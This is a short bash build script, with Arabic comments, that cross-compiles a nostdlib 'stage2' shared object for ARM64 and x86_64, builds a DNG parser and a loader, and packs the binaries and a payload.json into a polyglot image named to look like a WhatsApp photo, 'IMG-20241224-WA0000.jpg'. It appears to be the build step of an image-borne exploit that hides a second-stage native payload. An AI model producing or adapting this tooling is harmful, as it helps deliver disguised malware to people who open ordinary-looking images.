#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"
mkdir -p build

# ARM64 shared object
zig cc -target aarch64-linux-musl -nostdlib -shared -fPIC -O2 \
  -o build/libstage.so stage2.c

# x86_64 shared object
zig cc -target x86_64-linux-musl -nostdlib -shared -fPIC -O2 \
  -o build/libstage_x86_64.so stage2.c

# أدوات فحص x86_64
gcc -O2 -o build/dng_parser dng_parser.c
gcc -O0 -g -fsanitize=address -o build/dng_parser_asan dng_parser.c
gcc -O2 -o build/loader loader.c -ldl

# توليد polyglot
python3 build_polyglot.py \
  --so build/libstage.so \
  --add "lib/x86_64/libstage.so=build/libstage_x86_64.so" \
  --add "assets/payload.json=payload.json" \
  --opcodes 2048 \
  --out "IMG-20241224-WA0000.jpg"

python3 dng_inspect.py "IMG-20241224-WA0000.jpg"
